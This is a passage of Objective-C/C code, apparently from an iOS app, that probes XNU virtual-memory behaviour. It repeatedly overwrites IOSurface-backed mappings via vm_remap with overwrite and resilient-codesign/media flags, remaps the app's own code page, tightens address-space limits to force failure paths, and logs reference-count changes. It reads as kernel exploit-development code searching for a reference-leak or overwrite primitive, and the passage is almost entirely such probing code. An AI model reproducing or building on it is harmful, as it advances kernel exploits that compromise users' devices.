                                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                        }
                                    }
                                    anonOvw16Kr = akr;
                                    if (akr == KERN_SUCCESS) break;
                                }
                                ra0 = anonSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                    anonRef16 = rei0.ref_count;
                                    if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                }
                                vm_deallocate(mach_task_self(), anonSrc, vrSz * 2);
                            }
                            // Probe fresh untouched RESILIENT_MEDIA (0x40) mapping rmFresh as source over IOSurface-backed rmDst
                            vm_address_t rmFreshRaw = 0, rmFresh = 0;
                            if (vm_allocate(mach_task_self(), &rmFreshRaw, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && rmFreshRaw) {
                                vm_prot_t rfC = 0, rfM = 0;
                                if (vm_remap(mach_task_self(), &rmFresh, vrSz * 2, 0, VM_FLAGS_ANYWHERE | 0x40 /* RESILIENT_MEDIA */,
                                             mach_task_self(), rmFreshRaw, TRUE, &rfC, &rfM, VM_INHERIT_NONE) == KERN_SUCCESS && rmFresh) {
                                    *(volatile uint8_t *)rmFresh = 0x24;
                                    *(volatile uint8_t *)(rmFresh + vrSz) = 0x25;
                                }
                            }
                            vm_address_t rmSrcUse = rmFresh ? rmFresh : rmTarget;
                            vm_address_t rmDst = 0;
                            vm_prot_t dC = 0, dM = 0;
                            if (vm_remap(mach_task_self(), &rmDst, vrSz * 2, 0, VM_FLAGS_ANYWHERE,
                                         mach_task_self(), lSrc, FALSE, &dC, &dM, VM_INHERIT_NONE) == KERN_SUCCESS && rmDst) {
                                ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                    rmDstRefPre = rei0.ref_count;
                                    if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                }
                                ra0 = rmSrcUse; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                    rmFreshRefPre = rei0.ref_count;
                                    if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                }
                                vm_address_t dT = rmDst;
                                rmSrcKr = vm_remap(mach_task_self(), &dT, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                   mach_task_self(), rmSrcUse, FALSE, &dC, &dM, VM_INHERIT_NONE);
                                // Dedicated rmDst40 mapped to lSrc so rmSrc40Kr (0x4) & f49Kr (0x4) execute against intact lSrc backing
                                vm_address_t rmDst40 = 0;
                                vm_prot_t d40C = 0, d40M = 0;
                                if (vm_remap(mach_task_self(), &rmDst40, vrSz * 2, 0, VM_FLAGS_ANYWHERE,
                                             mach_task_self(), lSrc, FALSE, &d40C, &d40M, VM_INHERIT_NONE) == KERN_SUCCESS && rmDst40) {
                                    ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                    if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                        rm40RefPre = rei0.ref_count;
                                        if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                    }
                                    vm_address_t d40T = rmDst40;
                                    rmSrc40Kr = vm_remap(mach_task_self(), &d40T, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000 | 0x40,
                                                         mach_task_self(), rmSrcUse, FALSE, &d40C, &d40M, VM_INHERIT_NONE);
                                    d40T = rmDst40;
                                    f49Kr = vm_remap(mach_task_self(), &d40T, vrSz * 2, 0, 0x4049,
                                                     mach_task_self(), lSrc, FALSE, &d40C, &d40M, VM_INHERIT_NONE);
                                    ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                    if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                        rm40RefPost = rei0.ref_count;
                                        if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                    }
                                    vm_deallocate(mach_task_self(), rmDst40, vrSz * 2);
                                }
                                ra0 = rmSrcUse; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                    rmFreshRefPost = rei0.ref_count;
                                    if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                }
                                dT = rmDst;
                                rmSrcCpKr = vm_remap(mach_task_self(), &dT, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                     mach_task_self(), rmSrcUse, TRUE, &dC, &dM, VM_INHERIT_NONE);
                                dT = rmDst;
                                rmSrc40CpKr = vm_remap(mach_task_self(), &dT, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000 | 0x40,
                                                       mach_task_self(), rmSrcUse, TRUE, &dC, &dM, VM_INHERIT_NONE);
                                ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                    rmDstRefPost = rei0.ref_count;
                                    if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                }
                                vm_deallocate(mach_task_self(), rmDst, vrSz * 2);
                            }
                            if (rmFresh) vm_deallocate(mach_task_self(), rmFresh, vrSz * 2);
                            if (rmFreshRaw) vm_deallocate(mach_task_self(), rmFreshRaw, vrSz * 2);
                            vm_deallocate(mach_task_self(), rmTarget, vrSz * 2);
                        }
                        // Also probe RESILIENT_CODESIGN (0x20) target overwrite + copy=TRUE + vm_protect RW checks
                        vm_address_t rcsTarget = 0;
                        vm_prot_t rcsC = 0, rcsM = 0;
                        rcsMakeKr = vm_remap(mach_task_self(), &rcsTarget, vrSz * 2, 0, VM_FLAGS_ANYWHERE | 0x20 /* RESILIENT_CODESIGN */,
                                             mach_task_self(), rmRaw, FALSE, &rcsC, &rcsM, VM_INHERIT_NONE);
                        if (rcsMakeKr == KERN_SUCCESS && rcsTarget) {
                            vm_prot_t rcC = 0, rcM = 0;
                            vm_address_t rcT = rcsTarget;
                            rcsOvwKr = vm_remap(mach_task_self(), &rcT, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                mach_task_self(), lSrc, FALSE, &rcC, &rcM, VM_INHERIT_NONE);
                            vm_deallocate(mach_task_self(), rcsTarget, vrSz * 2);
                        }
                        vm_address_t rcsCpTarget = 0;
                        vm_prot_t rccC = 0, rccM = 0;
                        rcsCpKr = vm_remap(mach_task_self(), &rcsCpTarget, vrSz * 2, 0, VM_FLAGS_ANYWHERE | 0x20,
                                           mach_task_self(), rmRaw, TRUE, &rccC, &rccM, VM_INHERIT_NONE);
                        if (rcsCpKr == KERN_SUCCESS && rcsCpTarget) {
                            rcsProtKr = vm_protect(mach_task_self(), rcsCpTarget, vrSz * 2, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                            vm_address_t rccDst = 0;
                            if (vm_allocate(mach_task_self(), &rccDst, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && rccDst) {
                                vm_address_t rccT = rccDst;
                                rcsCpOvwKr = vm_remap(mach_task_self(), &rccT, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                      mach_task_self(), rcsCpTarget, TRUE, &rccC, &rccM, VM_INHERIT_NONE);
                                vm_deallocate(mach_task_self(), rccDst, vrSz * 2);
                            }
                            vm_deallocate(mach_task_self(), rcsCpTarget, vrSz * 2);
                        }
                        // Probe app's own __TEXT page (PAC-stripped) + mmap(MAP_PRIVATE | MAP_RESILIENT_CODESIGN) overwrite onto IOSurface-backed dst
#if defined(__arm64e__) || __has_feature(ptrauth_calls)
                        uintptr_t txtAnchorRaw = (uintptr_t)ptrauth_strip((void *)&KPMitigationTextAnchor, ptrauth_key_function_pointer);
#else
                        uintptr_t txtAnchorRaw = (uintptr_t)&KPMitigationTextAnchor;
#endif
                        vm_address_t txtPage = ((vm_address_t)txtAnchorRaw) & ~(vm_address_t)(vrSz - 1);
                        {
                            vm_address_t tqAddr = txtPage;
                            vm_size_t tqSz = 0;
                            vm_region_basic_info_data_64_t tqInfo = {0};
                            mach_msg_type_number_t tqCnt = VM_REGION_BASIC_INFO_COUNT_64;
                            mach_port_t tqObj = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &tqAddr, &tqSz, VM_REGION_BASIC_INFO_64,
                                             (vm_region_info_t)&tqInfo, &tqCnt, &tqObj) == KERN_SUCCESS) {
                                txtCurP = tqInfo.protection;
                                txtMaxP = tqInfo.max_protection;
                                if (tqObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), tqObj);
                            }
                        }
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            txtRefBase = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_address_t txtDst = 0;
                        vm_prot_t tdC = 0, tdM = 0;
                        if (vm_remap(mach_task_self(), &txtDst, vrSz, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), lSrc, FALSE, &tdC, &tdM, VM_INHERIT_NONE) == KERN_SUCCESS && txtDst) {
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRefPre = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_address_t tT = txtDst;
                            txtOvwKr = vm_remap(mach_task_self(), &tT, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                                mach_task_self(), txtPage, FALSE, &tdC, &tdM, VM_INHERIT_NONE);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRefMid = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_deallocate(mach_task_self(), txtDst, vrSz);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRefPost = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                        }
                        // Test copy=TRUE overwrite of txtPage onto a fresh un-overwritten lSrc-backed txtCpDst
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            txtCpRefBase = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_address_t txtCpDst = 0;
                        vm_prot_t tcC = 0, tcM = 0;
                        if (vm_remap(mach_task_self(), &txtCpDst, vrSz, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), lSrc, FALSE, &tcC, &tcM, VM_INHERIT_NONE) == KERN_SUCCESS && txtCpDst) {
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtCpRefPre = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_address_t tcT = txtCpDst;
                            txtCpOvwKr = vm_remap(mach_task_self(), &tcT, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                                  mach_task_self(), txtPage, TRUE, &tcC, &tcM, VM_INHERIT_NONE);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtCpRefMid = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_deallocate(mach_task_self(), txtCpDst, vrSz);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtCpRefPost = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                        }
                        // Test VM_FLAGS_FIXED | 0x4020 (OVERWRITE | RESILIENT_CODESIGN) with R-X txtPage (copy=FALSE and copy=TRUE)
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            txtRcsRefBase = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_address_t txtRcsDst = 0;
                        vm_prot_t trC = 0, trM = 0;
                        if (vm_remap(mach_task_self(), &txtRcsDst, vrSz, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), lSrc, FALSE, &trC, &trM, VM_INHERIT_NONE) == KERN_SUCCESS && txtRcsDst) {
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRcsRefPre = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_address_t trT = txtRcsDst;
                            txtRcsOvwKr = vm_remap(mach_task_self(), &trT, vrSz, 0, VM_FLAGS_FIXED | 0x4020,
                                                   mach_task_self(), txtPage, FALSE, &trC, &trM, VM_INHERIT_NONE);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRcsRefMid = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_deallocate(mach_task_self(), txtRcsDst, vrSz);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRcsRefPost = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                        }
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            txtRcsCpRefBase = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_address_t txtRcsCpDst = 0;
                        vm_prot_t trcC = 0, trcM = 0;
                        if (vm_remap(mach_task_self(), &txtRcsCpDst, vrSz, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), lSrc, FALSE, &trcC, &trcM, VM_INHERIT_NONE) == KERN_SUCCESS && txtRcsCpDst) {
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRcsCpRefPre = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_address_t trcT = txtRcsCpDst;
                            txtRcsCpKr = vm_remap(mach_task_self(), &trcT, vrSz, 0, VM_FLAGS_FIXED | 0x4020,
                                                  mach_task_self(), txtPage, TRUE, &trcC, &trcM, VM_INHERIT_NONE);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRcsCpRefMid = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_deallocate(mach_task_self(), txtRcsCpDst, vrSz);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                txtRcsCpRefPost = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                        }
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            mmRefBase = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_address_t mmDst = 0;
                        vm_prot_t mdC = 0, mdM = 0;
                        if (vm_remap(mach_task_self(), &mmDst, vrSz, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), lSrc, FALSE, &mdC, &mdM, VM_INHERIT_NONE) == KERN_SUCCESS && mmDst) {
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                mmRefPre = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            const char *exePath = NSBundle.mainBundle.executablePath.fileSystemRepresentation;
                            int exeFd = exePath ? open(exePath, O_RDONLY) : -1;
                            if (exeFd >= 0) {
                                errno = 0;
                                void *mm = mmap(NULL, vrSz, PROT_READ, MAP_PRIVATE | MAP_RESILIENT_CODESIGN, exeFd, 0);
                                mmErr = (mm != MAP_FAILED) ? 0 : errno;
                                if (mm != MAP_FAILED) {
                                    mmProtKr = vm_protect(mach_task_self(), (vm_address_t)mm, vrSz, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                                    vm_address_t mT = mmDst;
                                    mmOvwKr = vm_remap(mach_task_self(), &mT, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                                       mach_task_self(), (vm_address_t)mm, FALSE, &mdC, &mdM, VM_INHERIT_NONE);
                                    mT = mmDst;
                                    mmCpOvwKr = vm_remap(mach_task_self(), &mT, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                                         mach_task_self(), (vm_address_t)mm, TRUE, &mdC, &mdM, VM_INHERIT_NONE);
                                    vm_address_t mmDst2 = 0;
                                    if (vm_remap(mach_task_self(), &mmDst2, vrSz, 0, VM_FLAGS_ANYWHERE,
                                                 mach_task_self(), lSrc, FALSE, &mdC, &mdM, VM_INHERIT_NONE) == KERN_SUCCESS && mmDst2) {
                                        vm_address_t mT2 = mmDst2;
                                        mmRcsOvwKr = vm_remap(mach_task_self(), &mT2, vrSz, 0, VM_FLAGS_FIXED | 0x4000 | 0x20,
                                                              mach_task_self(), (vm_address_t)mm, FALSE, &mdC, &mdM, VM_INHERIT_NONE);
                                        vm_deallocate(mach_task_self(), mmDst2, vrSz);
                                    }
                                    munmap(mm, vrSz);
                                }
                                close(exeFd);
                            } else {
                                mmErr = errno;
                            }
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                mmRefMid = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_deallocate(mach_task_self(), mmDst, vrSz);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                mmRefPost = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                        }
                        vm_deallocate(mach_task_self(), rmRaw, vrSz * 2);
                    }

                    vm_address_t rDst = 0;
                    if (vm_allocate(mach_task_self(), &rDst, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && rDst) {
                        vm_deallocate(mach_task_self(), rDst + vrSz, vrSz);
                        struct rlimit oldLim = {0, 0};
                        if (getrlimit(RLIMIT_AS, &oldLim) == 0) {
                            struct rlimit tightLim = { (rlim_t)vrSz, oldLim.rlim_max };
                            errno = 0;
                            rlimRc = setrlimit(RLIMIT_AS, &tightLim);
                            rlimErr = (rlimRc == 0) ? 0 : errno;
                            if (rlimRc == 0) {
                                for (int ri = 0; ri < 5; ri++) {
                                    vm_prot_t rC2 = 0, rM2 = 0;
                                    vm_address_t rTarget = rDst;
                                    rlimOvwKr = vm_remap(mach_task_self(), &rTarget, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                         mach_task_self(), lSrc, FALSE, &rC2, &rM2, VM_INHERIT_NONE);
                                    if (rlimOvwKr == KERN_SUCCESS) break;
                                }
                                setrlimit(RLIMIT_AS, &oldLim);
                            }
                        }
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            refPostRlim = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_deallocate(mach_task_self(), rDst, vrSz);
                    }
                    // Probe >= 2GB (0x80000000) untouched sparse remap overwrite over IOSurface-backed head pages (27.0.1 helper_4608 KERN_NO_SPACE cleanup diff)
                    vm_size_t bigSz = (vm_size_t)0x80000000ULL;
                    vm_address_t rmBigSrc = 0, rmBigDst = 0;
                    rmBigAllocKr = vm_allocate(mach_task_self(), &rmBigSrc, bigSz, VM_FLAGS_ANYWHERE);
                    if (rmBigAllocKr == KERN_SUCCESS && rmBigSrc) {
                        kern_return_t dstKr = vm_allocate(mach_task_self(), &rmBigDst, bigSz, VM_FLAGS_ANYWHERE);
                        if (dstKr == KERN_SUCCESS && rmBigDst) {
                            vm_prot_t bC = 0, bM = 0;
                            vm_address_t bHead = rmBigDst;
                            vm_remap(mach_task_self(), &bHead, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                     mach_task_self(), lSrc, FALSE, &bC, &bM, VM_INHERIT_NONE);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                rmBigRefPre = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_address_t bT = rmBigDst;
                            rmBigOvwKr = vm_remap(mach_task_self(), &bT, bigSz, 0, VM_FLAGS_FIXED | 0x4000,
                                                  mach_task_self(), rmBigSrc, FALSE, &bC, &bM, VM_INHERIT_NONE);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                rmBigRefMid = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                            vm_deallocate(mach_task_self(), rmBigDst, bigSz);
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                rmBigRefPost = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }
                        } else {
                            rmBigAllocKr = dstKr;
                        }
                        vm_deallocate(mach_task_self(), rmBigSrc, bigSz);
                    }
                    vm_deallocate(mach_task_self(), lSrc, vrSz * 2);
                }
                CFRelease(leakSurf);
            }
            struct statfs sfs;
            memset(&sfs, 0, sizeof(sfs));
            statfs(NSTemporaryDirectory().fileSystemRepresentation, &sfs);
            [report appendFormat:@"  vm_remap_ovw_perm: perm=(alloc=0x%x,ovw=0x%x,ref=%u->%u) rlim=(rc=%d/%d,ovw=0x%x,ref->%u) resMed=(mk=0x%x,o1=0x%x,o16=0x%x,ref=%u->%u->%u) anon=(o1=0x%x,o16=0x%x,ref=%u->%u->%u) rmSrc=(0x%x,40=0x%x,49=0x%x,cp=0x%x,cp40=0x%x,ref=%u->%u,l40=%u->%u,fr=%u->%u) rmBig=(ak=0x%x,ovw=0x%x,ref=%u->%u->%u) resCS=(mk=0x%x,ovw=0x%x,cp=0x%x,prot=0x%x,cpOvw=0x%x,txt=0x%x:p=0x%x/0x%x:ref=%u->%u->%u->%u,txtCp=0x%x:ref=%u->%u->%u->%u,txtRcs=0x%x:ref=%u->%u->%u->%u,txtRcsCp=0x%x:ref=%u->%u->%u->%u,mm=0x%x/0x%x:p=0x%x:e=%d:rcs=0x%x:ref=%u->%u->%u->%u) tmpfs=(%s)\n",
             permAllocKr, permOvwKr, refPre, refPostPerm, rlimRc, rlimErr, rlimOvwKr, refPostRlim,
             rmMakeKr, rmOvw1Kr, rmOvw16Kr, refPre, refRm1, refRm16,
             anonOvw1Kr, anonOvw16Kr, anonRefPre, anonRef1, anonRef16,
             rmSrcKr, rmSrc40Kr, f49Kr, rmSrcCpKr, rmSrc40CpKr, rmDstRefPre, rmDstRefPost, rm40RefPre, rm40RefPost, rmFreshRefPre, rmFreshRefPost,
             rmBigAllocKr, rmBigOvwKr, rmBigRefPre, rmBigRefMid, rmBigRefPost,
             rcsMakeKr, rcsOvwKr, rcsCpKr, rcsProtKr, rcsCpOvwKr,
